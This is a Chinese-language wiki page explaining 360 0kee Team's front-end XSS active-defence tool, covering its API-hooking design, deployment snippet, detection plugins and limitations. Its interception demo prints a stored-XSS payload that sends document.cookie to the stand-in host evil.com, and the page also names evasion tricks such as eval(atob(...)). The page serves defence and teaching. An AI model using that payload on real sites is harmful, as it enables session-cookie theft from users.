---
title: 护心镜：360 0kee Team 前端 XSS 主动防御工具原理与实战
description: 系统梳理 360 0kee Team 自研前端 XSS 主动防御工具「护心镜」的核心原理、配置部署、检测插件体系及实战拦截效果，结合 XSS
  成因分类、传统防御局限、Hook 监控 DOM/关键函数的主动防御架构，形成从攻击溯源到主动防御的完整知识页面。
category: program-analysis
tags:
- '360'
- 0kee Team
- XSS
- 主动防御
- 前端安全
- 护心镜
- Hook
- DOM 监控
- CSP
- HttpOnly
- Chrome 扩展
- Res_Discover
- 漏洞挖掘
- 应急响应
date: 2024-12-19
updated: '2026-11-20'
---

## 概述

**护心镜** 是 360 0kee Team 自研的一款前端 XSS 主动防御工具，面向网站站长、Web 开发者及普通网民用户。其核心设计目标是：**通过 Hook XSS 常用敏感函数、监控 DOM 元素动态创建行为，实现对页面级 JavaScript 执行流的实时审计与拦截**，在攻击触发瞬间完成检测、告警与阻断，并配合预警中心实现安全团队的快速应急响应。

> 官方地址：<https://0kee.360.cn/hxj/#/>
> 资源收集辅助扩展：Res_Discover（Chrome Web Store）

## 背景：XSS 漏洞的高频特性与传统防御痛点

### XSS 在 SRC 漏洞库中的占比

360 SRC 后台数据统计显示，XSS 漏洞常年稳居提交量 Top 10。白帽子偏好提交 XSS 的原因在于：

- **门槛低、变种多**：XSS 平台（如 XSS Platform、BeEF 等）封装了 Cookie 窃取、钓鱼、键盘记录、CSRF 组合利用等现成 Payload，Script-kid 即可上手。
- **积分诱导**：反射型 XSS 低危 5–15 分（1 分 = 5 元），存储型/中危分值更高，成为刷分主力。
- **利用链长**：从偷 Cookie → 后台越权 → CSRF 改配置 → 上传 Getshell → 服务器沦陷，形成完整杀伤链。

### XSS 分类与典型危害

| 类型 | 触发方式 | 典型场景 | 绕过浏览器内置过滤器难度 |
|------|----------|----------|---------------------------|
| **反射型 XSS** | URL 参数携带 Payload，诱导点击 | 搜索框、跳转链接、错误回显页 | 高（现代浏览器 XSS Filter/ auditor 默认拦截） |
| **存储型 XSS** | Payload 入库，后续页面渲染时执行 | 评论、留言、文章、个人资料、工单系统 | 低（浏览器无法区分合法内容与恶意脚本） |
| **DOM 型 XSS** | 纯前端 JS 解析 `location.hash`/`search` 等不可信源写入 DOM | 单页应用、前端路由、富文本编辑器 | 极低（不经过服务端，WAF 无感知） |

**历史级存储型 XSS 蠕虫案例**：
- 2009 校内网蠕虫感染 500 万用户
- 2011 新浪微博蠕虫 1 小时感染 3 万用户
- 百度贴吧、人人网等社交平台均遭大规模爆发

> 相关实战复现：[[pikachu-target-writeup-part2-xss]]、[[xss-haozi-lab-walkthrough]]、[[discuz-x32-stored-dom-xss-bbcode-analysis]]、[[catfish-cms-stored-xss-analysis]]、[[xd-security-xss-vulnerability-notes-day25-28]]

## 传统 XSS 防御手段及其局限

| 防御层 | 代表技术 | 核心机制 | 典型局限 |
|--------|----------|----------|----------|
| **服务端过滤/转义** | `htmlspecialchars`、模板引擎自动转义、WAF 规则 | 对 `< > & " '` 实体编码 | 无法防御 DOM XSS、Flash XSS、上下文感知不足导致的绕过 |
| **前端过滤/净化** | DOMPurify、自定义 `innerHTML` 白名单、JS 库版本管控 | 客户端侧对不可信数据清洗 | 仅针对 DOM XSS 有效；维护成本高，易被新变种绕过 |
| **HttpOnly Cookie** | `Set-Cookie: session=xxx; HttpOnly` | 禁止 `document.cookie` 读取 | 仅防 Cookie 窃取，无法阻断钓鱼、键盘记录、CSRF 组合利用 |
| **Content Security Policy (CSP)** | `script-src 'self' https://cdn.example.com; object-src 'none'; base-uri 'self'` | 协议层限制脚本来源、禁用内联脚本、禁止 `eval` | 配置复杂，大型业务维护成本高；策略过宽被绕过，过严误伤业务 |
| **XSS 防火墙 (概念期)** | 客户端 JS 行为监控、虚拟补丁 | 运行时拦截可疑调用 | 缺乏成熟落地产品，规则维护难 |

> CSP 实战参考：[[xd-security-waf-bypass-techniques-day46-49]]（含 CSP 绕过案例）

## 护心镜：前端主动防御架构设计

### 核心检测原理

护心镜采用 **“Hook + 监控 + 策略决策”** 三层架构：

1. **函数 Hook 层**：重写/代理浏览器高危 API，拦截调用参数与调用栈。
   - 典型 Hook 目标：
     - `document.write` / `document.writeln`
     - `element.innerHTML` / `outerHTML` setter
     - `eval` / `Function` / `setTimeout` / `setInterval`（字符串参数形式）
     - `location.href` / `location.assign` / `location.replace`（跳转劫持）
     - `XMLHttpRequest.send` / `fetch`（数据外带）
     - `WebSocket` 构造函数（隐蔽通道）
     - `document.cookie` getter（Cookie 窃取）
     - `document.createElement('script')` / `appendChild`（动态脚本注入）
2. **DOM 变动监控层**：基于 `MutationObserver` 监听全文档节点插入、属性变更、字节码加载等事件，捕获未通过标准 API 注入的脚本（如 `srcdoc`、模板引擎渲染后的动态插入）。
3. **策略决策引擎**：
   - **放行**：命中白名单域名/资源哈希/开发者标记的可信代码段。
   - **提醒**：前端弹窗/Toast 提示用户“检测到可疑脚本执行，是否允许？”，并上报告警中心。
   - **阻断**：直接 `return`/`throw` 阻止恶意调用，记录完整调用栈、URL、时间戳、攻击 Payload。

### 部署模式

| 版本 | 适用场景 | 接入方式 |
|------|----------|----------|
| **开发者版** | 站长/开发者主动接入，保护自有业务 | 在页面 `<head>` 首部引入配置 + 核心 JS |
| **网民版** | 普通用户安装浏览器扩展，保护浏览全网 | Chrome/Edge 扩展商店一键安装 |

#### 开发者版接入代码示例

```html
<!-- 1. 配置段（必须在核心代码之前） -->
<script type="text/javascript">
var hxj_config = {
  project_key: "******(平台分配的项目密钥)",
  domain_white: ["0kee.360.cn", "cdn.example.com", "api.trusted.com"], // 受信第三方资源域名
  enable_plugin: {
    cookie_steal: true,      // Cookie 窃取检测
    form_hijack: true,       // 表单劫持/钓鱼检测
    webshell_upload: true,   // Webshell 上传行为检测
    phishing: true,          // 钓鱼页面检测
    // ... 其余插件见控制台
  },
  action_mode: "alert"       // "pass" | "alert" | "block"
};
</script>

<!-- 2. 核心引擎（建议合并到公共静态模版或与 jQuery 等库打包） -->
<script type="text/javascript" src="https://res.0kee.com/hxj.min.js"></script>
```

> **最佳实践**：将上述代码植入全站公共 Layout/模版 `<head>` 顶部，或与现有前端构建流程（Webpack/Rollup/Vite）合并输出，确保全页面覆盖、零遗漏。

### 资源白名单自动化采集：Res_Discover

手工维护 `domain_white` 易遗漏。0kee Team 配套开发 **Res_Discover** Chrome 扩展，一键扫描当前页面加载的所有第三方资源（图片、CSS、JS、Flash、Video、iframe `src` 等），导出标准域名列表供 `hxj_config.domain_white` 直接使用。

- 扩展地址：<https://chrome.google.com/webstore/detail/resdiscover/fobmnepngipfbmfmoocoikchdilekepc>

## 实战拦截效果演示：QQ 邮箱 Cookie 窃取案例

### 攻击构造

攻击者在存在存储型 XSS 的页面注入：

```html
<img src=x onerror="new Image().src='//evil.com/steal?c='+document.cookie">
```

### 护心镜拦截流程

1. **Hook 触发**：`document.cookie` getter 被 Hook，捕获调用上下文。
2. **特征匹配**：识别调用栈中存在 `onerror` 事件处理器、动态创建 `Image` 对象、外带数据至非白名单域名 `evil.com`。
3. **策略执行**（配置 `action_mode: "alert"`）：
   - 前端弹窗提示：**“检测到疑似 Cookie 窃取行为，目标域名：evil.com，是否允许执行？”**
   - 同时向预警中心推送告警，含字段：
     - `alert_source`: 触发页面完整 URL
     - `call_stack`: 完整 JS 调用栈（便于溯源定位注入点）
     - `payload_snippet`: 截取的恶意代码片段
     - `plugin_name`: `cookie_steal`
4. **应急响应**：安全人员在预警中心点击告警，直接跳转复现页面，结合调用栈定位存储型 XSS 入库字段，分钟级完成漏洞确认与下线。

> 效果截图见原文：拦截弹窗、预警中心告警详情（含调用栈、告警源 URL）

## 插件体系与可扩展性

护心镜采用 **插件化架构**，每个插件对应一类 XSS 利用场景，可按需开启：

| 插件标识 | 检测目标 | 典型 Hook/监控点 |
|----------|----------|-------------------|
| `cookie_steal` | Cookie/Session 窃取 | `document.cookie` getter、`document.referrer` 读取 |
| `form_hijack` | 表单劫持/钓鱼 | `form.submit`、动态创建 `<form action="evil.com">`、键盘事件监听 |
| `webshell_upload` | 后台上传点 Getshell | `FormData.append` 含可执行后缀、上传接口异常参数 |
| `phishing` | 伪造登录框/钓鱼页 | DOM 高仿登录表单、输入框 `onblur`/`onchange` 窃取明文 |
| `keylogger` | 键盘记录 | `document.onkeydown`/`onkeypress` 全局监听 |
| `csrf_exploit` | CSRF 组合利用 | 隐式 `XMLHttpRequest`/`fetch` 发送状态改变类请求 |
| `dom_xss` | DOM 型 XSS | `location.hash/search` 读取后直接赋值 `innerHTML`/`eval` |
| `malicious_redirect` | 恶意跳转 | `location.href` 赋值非白名单域、`<meta http-equiv="refresh">` 注入 |

> 后续版本支持**自定义插件 SDK**，开发者可编写 YAML/JSON 规则描述新攻击特征，热加载生效，无需重新发布核心 JS。

## 与现有安全体系的协同定位

| 场景 | 护心镜角色 | 互补组件 |
|------|------------|----------|
| **SDLC 左移** | 代码审计/SAST 无法覆盖的运行时动态注入（第三方广告 SDK、用户生成内容渲染） | [[code-audit-art-series-intro]]、[[xd-security-code-audit-notes-day50-57]] |
| **WAF/网关层** | 补齐 WAF 对加密流量（HTTPS）、DOM XSS、前端路由参数的盲区 | [[xd-security-waf-bypass-techniques-day46-49]] |
| **CSP 策略** | 作为 CSP 的“运行时补丁”：CSP 策略过宽时护心镜兜底；CSP 策略过严误伤业务时护心镜可放行受信内联脚本 | — |
| **应急响应** | 提供**实时告警 + 完整调用栈 + 受害页面 URL**，缩短 MTTR（平均修复时间） | [[security-incident-response-webshell-case-study]]、[[xd-security-incident-response-notes]] |
| **红蓝对抗/HVV** | 蓝队部署在核心业务前端，实时感知红队 XSS 利用尝试，配合蜜罐页面诱捕 | [[redteam-hw-opsec-guidelines]]、[[xd-security-blue-team-defense]] |

## 部署检查清单

1. **资产梳理**：导出全站域名列表，识别所有需保护的业务入口（主站、子站、管理后台、H5 活动页、小程序 WebView 页面）。
2. **白名单收集**：批量运行 Res_Discover 扫描各业务页面，汇总去重生成 `domain_white` 总表。
3. **插件策略制定**：
   - 核心业务（后台、支付、用户中心）：`action_mode: "block"`，全插件开启。
   - 普通展示页：`action_mode: "alert"`，开启高危插件（Cookie 窃取、钓鱼、跳转）。
   - 灰度期：首周 `action_mode: "pass"` 仅记录日志，分析误报后逐步收紧。
4. **接入验证**：在测试环境植入已知 XSS Payload（反射/存储/DOM），确认拦截/告警触发、调用栈可读、预警中心可达。
5. **监控大盘**：对接预警中心 API，将告警计数、Top 攻击类型、Top 受害页面接入安全运营仪表盘（Grafana/Datadog/自研）。
6. **版本升级**：关注 `hxj.min.js` 版本号，核心引擎升级无需改动业务代码，仅需确认 CDN 缓存刷新。

## 局限性与对抗视角

| 局限点 | 说明 | 缓解建议 |
|--------|------|----------|
| **同源策略限制** | 无法 Hook 跨域 iframe 内部 JS 执行 | 要求业务方在嵌入页同步接入护心镜，或采用 CSP `frame-ancestors` 限制嵌套 |
| **极早期注入** | 若恶意脚本在护心镜加载**之前**执行（如 `<head>` 内联脚本优先），可能漏检 | 强制要求护心镜配置段置于 `<head>` **第一行**，或通过 HTTP 头 `Link: <hxj.min.js>; rel=preload; as=script` 预加载 |
| **混淆/加密 Payload** | 攻击者对 Payload 进行多层编码、运行时解密 `eval(atob(...))` | Hook `atob`/`btoa`/`decodeURIComponent` 等解码函数，递归解码检测；结合 AST 静态分析在构建期扫描 |
| **原生 API 绕过** | 直接操作 `document.createElement('script').src = data:` 协议 | 监控 `HTMLScriptElement.src` setter 与 `document.write` 含 `data:` 协议的写入 |
| **移动端 WebView** | 部分旧版 WebView 不支持 `MutationObserver`/`Proxy` | 提供 Polyfill 降级方案；推荐业务升级 WebView 内核（Android System WebView / iOS WKWebView） |

> 对抗技术参考：[[argument-spoofing-edr-evasion]]（EDR 绕过思路迁移至前端 Hook 对抗）、[[inceptor-av-edr-evasion-framework]]（免杀框架对 Hook 的对抗手法）

## 生态工具链与扩展阅读

| 工具/平台 | 定位 | 关联说明 |
|-----------|------|----------|
| **360 SRC** | 漏洞响应平台 | 护心镜告警可一键转单至 SRC 工单系统 | [[360bugcloud-vulnerability-response-platform]] |
| **360 Quake** | 网络空间测绘 | 结合 Quake 资产测绘发现未接入护心镜的历史遗留资产 | [[360-quake-search-syntax-usage-tips]]、[[src-asset-collection-vulnerability-hunting-workflow]] |
| **FirmwareTotal** | IoT 固件分析 | 固件内嵌 Web 管理界面的 XSS 批量扫描与护心镜嵌入式部署 | [[firmwaretotal-iot-firmware-analysis-platform]] |
| **BeEF / XSS Platform** | 攻击侧验证 | 红队使用标准平台验证护心镜拦截覆盖率 | [[xd-security-blue-team-defense]] |
| **DOMPurify / sanitize-html** | 服务端/客户端净化库 | 作为护心镜的“预处理层”双重保障 | — |
| **CSP Evaluator** | CSP 策略审计 | 配合护心镜配置审计，发现策略盲区 | — |

## 总结

护心镜通过 **“Hook 敏感 API + MutationObserver 监控 DOM 变更 + 插件化特征库 + 三模式决策（放行/提醒/阻断）+ 预警中心联动”** 的工程化组合，将 XSS 防御从“事后扫描修复”推进到“**运行时主动防御 + 实时感知 + 分钟级响应**”的新阶段。其核心价值在于：

1. **零业务改造**：仅需一行 JS 引入，无需修改后端模板、无需重新发布容器镜像。
2. **全品类覆盖**：同时防御反射型、存储型、DOM 型 XSS 及组合利用链（CSRF、钓鱼、键盘记录、Webshell 上传）。
3. **可观测性强**：完整调用栈 + 攻击 Payload + 受害页面 URL，直接定位代码行级漏洞根因。
4. **对抗弹性**：插件热更新、自定义规则 SDK、白名单自动化采集，降低运维门槛。

> **适用建议**：所有面向公网的 Web 业务（特别是含 UGC、富文本、第三方广告 SDK、单页应用的系统）建议纳入护心镜防护体系，并将其纳入 **SDLC 安全基线**、**HVV 蓝队必备清单** 与 **应急响应 SOP** 中。

---

## 交叉引用索引

- XSS 实战靶场与绕过技巧：[[pikachu-target-writeup-part2-xss]]、[[xss-haozi-lab-walkthrough]]、[[xd-security-xss-vulnerability-notes-day25-28]]
- CMS 存储型 XSS 代码审计案例：[[catfish-cms-stored-xss-analysis]]、[[discuz-x32-stored-dom-xss-bbcode-analysis]]、[[leanote-markdown-xss-to-electron-rce-case-study]]、[[aspnet-cookieless-xss]]
- HTTP 头伪造导致存储型 XSS：[[http-header-forgery-stored-xss]]
- 360 安全生态工具：[[360bugcloud-vulnerability-response-platform]]、[[360-quake-search-syntax-usage-tips]]、[[nirvan-team-ios-security-research]]、[[zipperdown-vulnerability-analysis]]
- 蓝队防御与应急响应体系：[[xd-security-blue-team-defense]]、[[security-incident-response-webshell-case-study]]、[[redteam-hw-opsec-guidelines]]
- 代码审计方法论：[[code-audit-art-series-intro]]、[[code-audit-global-protection-blindspots]]、[[xd-security-code-audit-notes-day50-57]]
- WAF 绕过与 CSP 实战：[[xd-security-waf-bypass-techniques-day46-49]]
- 资产收集与漏洞挖掘流程：[[src-asset-collection-vulnerability-hunting-workflow]]、[[vulnerability-mining-recon-aiqicha-fofa]]
- IoT 固件 Web 界面安全：[[firmwaretotal-iot-firmware-analysis-platform]]、[[iot-firmware-security-issue-taxonomy]]
- 对抗 Hook 的 EDR 绕过技术迁移：[[argument-spoofing-edr-evasion]]、[[inceptor-av-edr-evasion-framework]]、[[memory-scanning-tools-evasion-techniques]]

## 来源

- [360安全应急响应中心-201408-202303_259](../sources/360安全应急响应中心-201408-202303_259.md)
